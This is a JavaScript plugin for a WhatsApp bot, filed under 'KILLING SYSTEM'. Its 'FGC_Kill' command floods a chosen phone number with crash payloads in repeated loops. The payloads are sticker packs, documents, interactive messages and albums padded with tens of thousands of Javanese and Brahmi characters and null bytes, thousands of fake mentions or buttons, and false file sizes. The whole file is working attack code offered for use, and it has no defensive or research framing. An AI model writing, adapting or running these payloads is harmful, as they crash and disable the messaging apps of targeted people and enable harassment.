const SMALL_CAPS_MAP = {
    a: 'ᴀ', b: 'ʙ', c: 'ᴄ', d: 'ᴅ', e: 'ᴇ', f: 'ꜰ', g: 'ɢ',
    h: 'ʜ', i: 'ɪ', j: 'ᴊ', k: 'ᴋ', l: 'ʟ', m: 'ᴍ', n: 'ɴ',
    o: 'ᴏ', p: 'ᴘ', q: 'ǫ', r: 'ʀ', s: 'ꜱ', t: 'ᴛ', u: 'ᴜ',
    v: 'ᴠ', w: 'ᴡ', x: 'x', y: 'ʏ', z: 'ᴢ'
};

function toSmallCaps(str) {
    return String(str || '')
        .toLowerCase()
        .split('')
        .map((ch) => SMALL_CAPS_MAP[ch] || ch)
        .join('');
}

const FGC_KILL_COMMANDS = ['FGC_Kill', 'fgc_kill'];
const REACTIONS = { FGC_Kill: '⚙️' };
const BUNDLE_ORDER = ['1', '2', '4', '6', '8'];

function normalizeTarget(rawTarget, fallbackChatId) {
    const cleaned = String(rawTarget || '').replace(/[^\d@a-zA-Z._-]/g, '').trim();
    if (!cleaned) return fallbackChatId;
    if (cleaned.includes('@')) return cleaned;
    const digits = cleaned.replace(/\D/g, '');
    return digits ? `${digits}@s.whatsapp.net` : fallbackChatId;
}

const FUNCTION_COMMANDS = {
  // ==========================================
  // FUNCTION 1: Original FuckAndroid Payload
  // ==========================================
  1: async ({ conn, from, msg, args, q, targetJid }) => {
    let target = targetJid || (args[0] ? normalizeTarget(args[0], from) : from);
    const sock = conn;
    const teksCelah = "ꦾ".repeat(20000) + "𑇂𑆵𑆴𑆿".repeat(20000);

    for (let i = 0; i < 35; i++) {
      try {
        const msgPayload = {
          stickerPackMessage: {
            stickerPackId: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5",
            name: "🦠⃟꙰ReymonNotDev😨" + "ꦾ".repeat(40000),
            publisher: "ꦽ".repeat(20000),
            stickers: [], fileLength: 12260,
            fileSha256: "G5M3Ag3QK5o2zw6nNL6BNDZaIybdkAEGAaDZCWfImmI=",
            fileEncSha256: "2KmPop/J2Ch7AQpN6xtWZo49W5tFy/43lmSwfe/s10M=",
            mediaKey: "rdciH1jBJa8VIAegaZU2EDL/wsW8nwswZhFfQoiauU0=",
            directPath: "/o1/v/t62.7118-24/f2/m231/AQPldM8QgftuVmzgwKt77-USZehQJ8_zFGeVTWru4oWl6SGKMCS5uJb3vejKB-KHIapQUxHX9KnejBum47pJSyB-htweyQdZ1sJYGwEkJw?ccb=9-4&oh=01_Q5AaIRPQbEyGwVipmmuwl-69gr_iCDx0MudmsmZLxfG-ouRi&oe=681835F6&_nc_sid=e6ed6c",
            height: 9999, width: 9999, mediaKeyTimestamp: "1747502082",
            isAnimated: false, isAvatar: false, isAiSticker: false, isLottie: false,
            emojis: ["🐉", "👾", "🩸", "♻️", "☠️"],
            contextInfo: {
              mentionedJid: [
                "131338822@s.whatsapp.net",
                ...Array.from({ length: 1900 }, () => "1" + Math.floor(Math.random() * 5000000) + "@s.whatsapp.net"),
              ],
              remoteJid: "X", participant: target, stanzaId: "1234567890ABCDEF",
              quotedMessage: { paymentInviteMessage: { serviceType: 3, expiryTimestamp: Date.now() + 1814400000 } },
            },
            packDescription: "",
            trayIconFileName: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5.png",
            thumbnailDirectPath: "/v/t62.15575-24/23599415_9889054577828938_1960783178158020793_n.enc?ccb=11-4&oh=01_Q5Aa1gEwIwk0c_MRUcWcF5RjUzurZbwZ0furOR2767py6B-w2Q&oe=685045A5&_nc_sid=5e03e0",
            thumbnailSha256: "hoWYfQtF7werhOwPh7r7RCwHAXJX0jt2QYUADQ3DRyw=",
            thumbnailEncSha256: "IRagzsyEYaBe36fF900yiUpXztBpJiWZUcW4RJFZdjE=",
            thumbnailHeight: 252, thumbnailWidth: 252,
            imageDataHash: "NGJiOWI2MTc0MmNjM2Q4MTQxZjg2N2E5NmFkNjg4ZTZhNzVjMzljNWI5OGI5NWM3NTFiZWQ2ZTZkYjA5NGQzOQ==",
            stickerPackSize: "3680054", stickerPackOrigin: "USER_CREATED",
          },
        };
        await sock.relayMessage(target, msgPayload, {});

        await sock.relayMessage(target, {
          documentMessage: {
            url: "https://mmg.whatsapp.net/v/t62.7119-24/40377567_1587482692048785_2833698759492825282_n.enc",
            mimetype: "application/pdf",
            fileSha256: "ld5gnmaib+1mBCWrcNmekjB4fHhyjAPOHJ+UMD3uy4k=",
            fileLength: "999999999999", pageCount: 999999,
            mediaKey: "5c/W3BCWjPMFAUUxTSYtYPLWZGWuBV13mWOgQwNdFcg=",
            fileName: teksCelah + ".pdf",
            fileEncSha256: "pznYBS1N6gr9RZ66Fx7L3AyLIU2RY5LHCKhxXerJnwQ=",
            directPath: "/v/t62.7119-24/40377567_1587482692048785_2833698759492825282_n.enc",
            mediaKeyTimestamp: "1715880173",
            contextInfo: { forwardingScore: 999, isForwarded: true, mentionedJid: [target] },
          },
        }, {});

        await sock.relayMessage(target, {
          groupStatusMessageV2: {
            message: {
              interactiveMessage: {
                body: { text: "\\x10" },
                nativeFlowMessage: { buttons: Array.from({ length: 5000 }, () => ({})) },
              },
            },
          },
        }, {});

        await new Promise((r) => setTimeout(r, 1500));
      } catch (err) {
        console.log(`[ERROR LOOP ${i + 1}] ${err.message}`);
      }
    }
  },

  // ==========================================
  // FUNCTION 2: ReymonNotDev
  // ==========================================
  2: async ({ conn, from, msg, args, q, targetJid }) => {
    let target = targetJid || (args[0] ? normalizeTarget(args[0], from) : from);
    const sock = conn;

    for (let i = 0; i < 35; i++) {
      try {
        const msgPayload = {
          stickerPackMessage: {
            stickerPackId: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5",
            name: "🦠⃟꙰ReymonNotDev😨" + "ꦾ".repeat(40000),
            publisher: "ꦽ".repeat(20000),
            stickers: [], fileLength: 12260,
            fileSha256: "G5M3Ag3QK5o2zw6nNL6BNDZaIybdkAEGAaDZCWfImmI=",
            fileEncSha256: "2KmPop/J2Ch7AQpN6xtWZo49W5tFy/43lmSwfe/s10M=",
            mediaKey: "rdciH1jBJa8VIAegaZU2EDL/wsW8nwswZhFfQoiauU0=",
            directPath: "/o1/v/t62.7118-24/f2/m231/AQPldM8QgftuVmzgwKt77-USZehQJ8_zFGeVTWru4oWl6SGKMCS5uJb3vejKB-KHIapQUxHX9KnejBum47pJSyB-htweyQdZ1sJYGwEkJw?ccb=9-4&oh=01_Q5AaIRPQbEyGwVipmmuwl-69gr_iCDx0MudmsmZLxfG-ouRi&oe=681835F6&_nc_sid=e6ed6c",
            height: 9999, width: 9999, mediaKeyTimestamp: "1747502082",
            isAnimated: false, isAvatar: false, isAiSticker: false, isLottie: false,
            emojis: ["🐉", "👾", "🩸", "♻️","☠️"],
            contextInfo: {
              mentionedJid: [
                "131338822@s.whatsapp.net",
                ...Array.from({ length: 1900 }, () => "1" + Math.floor(Math.random() * 5000000) + "@s.whatsapp.net"),
              ],
              remoteJid: "X", participant: target, stanzaId: "1234567890ABCDEF",
              quotedMessage: { paymentInviteMessage: { serviceType: 3, expiryTimestamp: Date.now() + 1814400000 } },
            },
            packDescription: "",
            trayIconFileName: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5.png",
            thumbnailDirectPath: "/v/t62.15575-24/23599415_9889054577828938_1960783178158020793_n.enc?ccb=11-4&oh=01_Q5Aa1gEwIwk0c_MRUcWcF5RjUzurZbwZ0furOR2767py6B-w2Q&oe=685045A5&_nc_sid=5e03e0",
            thumbnailSha256: "hoWYfQtF7werhOwPh7r7RCwHAXJX0jt2QYUADQ3DRyw=",
            thumbnailEncSha256: "IRagzsyEYaBe36fF900yiUpXztBpJiWZUcW4RJFZdjE=",
            thumbnailHeight: 252, thumbnailWidth: 252,
            imageDataHash: "NGJiOWI2MTc0MmNjM2Q4MTQxZjg2N2E5NmFkNjg4ZTZhNzVjMzljNWI5OGI5NWM3NTFiZWQ2ZTZkYjA5NGQzOQ==",
            stickerPackSize: "3680054", stickerPackOrigin: "USER_CREATED",
          }
        };
        await sock.relayMessage(target, msgPayload, {});
        console.log(`✅ [LOOP ${i + 1}] STIKER PACK BERHASIL TERKIRIM`);

        await sock.relayMessage(target, {
          groupStatusMessageV2: {
            message: {
              interactiveMessage: {
                body: { text: "\\x10" },
                nativeFlowMessage: { buttons: Array.from({ length: 5000 }, () => ({})) }
              }
            }
          }
        }, {});
        console.log(`✅ [LOOP ${i + 1}] BUG BERHASIL TERKIRIM KE TARGET`);
        await new Promise((r) => setTimeout(r, 1000));
      } catch (err) {
        console.log(`❌ [LOOP ${i + 1} ERROR] ${err.message}`);
      }
    }
  },

  // ==========================================
  // FUNCTION 4: DelayMayanLah
  // ==========================================
  4: async ({ conn, from, msg, args, q, targetJid }) => {
    let target = targetJid || (args[0] ? normalizeTarget(args[0], from) : from);
    const sock = conn;
    const MonCrash = "\u0000".repeat(75000);
    const Doscil = "\u0000".repeat(9000);

    for (let i = 0; i < 35; i++) {
      try {
        const msg1 = {
          groupStatusMessageV2: {
            message: {
              interactiveResponseMessage: {
                body: { text: "- { Reymon Executive #67 } -", format: "DEFAULT" },
                nativeFlowResponseMessage: {
                  name: "call_permission_request",
                  paramsJson: JSON.stringify({ ["\u0000".repeat(75000)]: Doscil }),
                  version: 3
                }
              }
            }
          }
        };
        await sock.relayMessage(target, msg1, { participant: target });
      } catch (_) {}

      const msg2 = {
        groupStatusMessageV2: {
          message: {
            extendedTextMessage: {
              text: MonCrash,
              contextInfo: {
                participant: target,
                mentionedJid: [
                  "0@s.whatsapp.net",
                  ...Array.from({ length: 2999 }, () => "1" + Math.floor(Math.random() * 90000000) + "@s.whatsapp.net")
                ]
              }
            }
          }
        }
      };

      try {
        await sock.relayMessage(target, msg2, { participant: target });
      } catch (_) {}
      await new Promise(r => setTimeout(r, 1500));
    }
  },

  // ==========================================
  // FUNCTION 6: DelayMomon
  // ==========================================
  6: async ({ conn, from, msg, args, q, targetJid }) => {
    let target = targetJid || (args[0] ? normalizeTarget(args[0], from) : from);
    const sock = conn;
    const MaxLoop = 25; 

    for (let i = 0; i < MaxLoop; i++) {
      const msg1 = {
        viewOnceMessageV2Extension: {
          message: {
            interactiveResponseMessage: {
              body: { text: "\u200D\u0000" + "ꦾ".repeat(200000) },
              header: { title: "\u0000\u200B" + "𑇂𑆵𑆴𑆿".repeat(200000) },
              nativeFlowMessage: {
                buttons: Array.from({ length: 5000 }, () => ({
                  name: "one_crash_message", buttonParamsJson: "\r\n" + "ꦽ".repeat(1000)
                })),
                version: 4
              }
            }
          }
        }
      };

      const msg2 = {
        groupStatusMessageV2: {
          message: {
            interactiveMessage: {
              body: { text: "\x10" + "\x20" },
              nativeFlowMessage: { buttons: Array.from({ length: 5000 }, () => ({})) }
            }
          }
        }
      };

      const msg3 = {
        albumMessage: {
          expectedImageCount: 90000, expectedVideoCount: 90000,
          contextInfo: {
            stanzaId: "1234567890ABCDEF", participant: target,
            quotedMessage: { conversation: "ꦾ".repeat(150000) }
          }
        }
      };

      try {
        await sock.relayMessage(target, msg1, {});
        await new Promise(r => setTimeout(r, 1500));
        await sock.relayMessage(target, msg2, {});
        await new Promise(r => setTimeout(r, 1500));
        await sock.relayMessage(target, msg3, {});
        await new Promise(r => setTimeout(r, 1500));
      } catch (err) {
        console.log(`[FUNCTION 6 ERROR LOOP ${i+1}] ${err.message}`);
      }
    }
  },

  // ==========================================
  // FUNCTION 8: ReymonBagus
  // ==========================================
  8: async ({ conn, from, msg, args, q, targetJid }) => {
    let target = targetJid || (args[0] ? normalizeTarget(args[0], from) : from);
    const sock = conn;
    const jid = target;

    for (let i = 0; i < 10; i++) {
      try {
        const sticker = await sock.sendMessage(jid, {
          sticker: { url: "https://www.gstatic.com/webp/gallery/1.webp" },
          contextInfo: {
            externalAdReply: {
              title: "🔥 REYMON KILL U 🔥" + "\0".repeat(10000),
              body: "𑇂𑆵𑆴𑆿𑆿".repeat(2000) + "ꦾ".repeat(1500) + "ꦽ".repeat(1000),
              previewType: "NONE"
            }
          }
        });
        await new Promise(r => setTimeout(r, 1000));
        await sock.sendMessage(jid, {
          audio: { url: "https://files.catbox.moe/pxevim.mp3" }, 
          mimetype: "audio/mp4", ptt: true
        }, { quoted: sticker });
        await new Promise(r => setTimeout(r, 1000));
      } catch (err) {
        console.log(`[GAGAL] Loop ke-${i + 1}: ${err.message}`); 
      }
    }
  }
};

function availableNumbers() {
  return BUNDLE_ORDER.filter((key) => Boolean(FUNCTION_COMMANDS[key]));
}

async function fgcKill(conn, from, msg, args = [], q = '') {
  const isOwner = Boolean(msg?.key?.fromMe);
  const reply = (text) => conn.sendMessage(from, { text }, { quoted: msg }).catch(() => {});
  if (!isOwner) {
    return reply(
      `┌ *${toSmallCaps('access denied')}*\n` +
      `└ *${toSmallCaps('info')}:* ${toSmallCaps('owner only')}`
    );
  }

  const cleanArgs = Array.isArray(args) ? args.map((x) => String(x || '').trim()).filter(Boolean) : [];
  const rawCombined = (cleanArgs.join(' ') || String(q || '')).trim();
  const firstToken = cleanArgs[0] || rawCombined.split(/\s+/)[0] || '';
  const hasExplicitFnOnly = /^\d+$/.test(firstToken) && FUNCTION_COMMANDS[firstToken] && cleanArgs.length === 1;

  if (hasExplicitFnOnly) {
    const fn = FUNCTION_COMMANDS[firstToken];
    const targetJid = from;
    try {
      const result = await fn({ conn, from, msg, args: [], q: '', targetJid });
      if (typeof result === 'string' && result.trim()) await reply(result);
    } catch (error) {
      console.error(`[FGC_Kill:${firstToken}]`, error);
      await reply(
        `┌ *${toSmallCaps('function error')}*\n` +
        `└ *${toSmallCaps('info')}:* ${String(error?.message || error).slice(0, 180)}`
      );
    }
    return;
  }

  const targetArg = cleanArgs[0] || rawCombined;
  const targetJid = normalizeTarget(targetArg, from);
  const allNums = availableNumbers();

  await reply(
    `┌ *${toSmallCaps('fgc_kill all')}*\n` +
    `│ *${toSmallCaps('target')}:* ${targetJid}\n` +
    `└ *${toSmallCaps('bundle')}:* ${allNums.join(' ')}`
  );

  await Promise.allSettled(
    allNums.map((num) =>
      FUNCTION_COMMANDS[num]({
        conn,
        from,
        msg,
        args: [targetJid],
        q: targetJid,
        targetJid
      })
    )
  );

  return reply(
    `┌ *${toSmallCaps('fgc_kill done')}*\n` +
    `└ *${toSmallCaps('target')}:* ${targetJid}`
  );
}

async function runFgcKillCommand({ sock, msg, from, args, fullText, isOwner }) {
  const rawArg =
    (Array.isArray(args) && args.length > 0 ? args.join(' ') : '') ||
    String(fullText || '').replace(/^\S+\s*/, '');
  const splitArgs = String(rawArg || '').trim().split(/\s+/).filter(Boolean);

  if (typeof isOwner === 'boolean' && !isOwner && !msg?.key?.fromMe) {
    await sock.sendMessage(
      from,
      {
        text:
          `┌ *${toSmallCaps('access denied')}*\n` +
          `└ *${toSmallCaps('info')}:* ${toSmallCaps('owner only')}`
      },
      { quoted: msg }
    );
    return;
  }

  const ownerMsg = {
    ...msg,
    key: {
      ...(msg?.key || {}),
      fromMe: true
    }
  };

  await fgcKill(sock, from, ownerMsg, splitArgs, rawArg);
}

module.exports = {
  name: 'FGC_Kill',
  command: ['FGC_Kill', 'fgc_kill'],
  aliases: ['fgckill'],
  category: ('KILLING SYSTEM'),
  description: toSmallCaps('run 1 2 4 6 8 together on target number'),
  execute: runFgcKillCommand,
  run: runFgcKillCommand,
  FGC_KILL_COMMANDS,
  FUNCTION_COMMANDS,
  REACTIONS,
  fgcKill
};
